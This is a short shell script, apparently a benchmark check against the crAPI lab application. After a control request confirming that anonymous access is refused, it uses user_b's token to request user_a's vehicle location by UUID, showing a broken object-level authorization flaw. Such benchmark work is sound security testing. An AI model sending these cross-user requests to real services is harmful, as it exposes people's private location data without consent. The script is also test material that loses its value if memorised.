#!/bin/sh
# Ideolect · Securenetes | securenetes-bench | SPDX-License-Identifier: Apache-2.0 | (c) 2026 Mahammadali Palsaniya (Ideolect)
# BOLA: user_b reads user_a's vehicle location (fullName canary) by vehicle UUID.
set -eu
B=${BASE:-http://crapi-web}
CODE=$(curl -sS --max-time 10 -o /dev/null -w '%{http_code}' "$B/identity/api/v2/vehicle/$TARGET_VEHICLE_UUID/location")
[ "$CODE" = 401 ] || { echo "CONTROL_FAILED anon=$CODE"; exit 2; }
curl -sS --max-time 10 -o /dev/null "$B/identity/api/auth/jwks.json"
echo 'CONTROL_OK'
curl -sS --max-time 10 "$B/identity/api/v2/vehicle/$TARGET_VEHICLE_UUID/location" -H "Authorization: Bearer $USER_B_TOKEN"; echo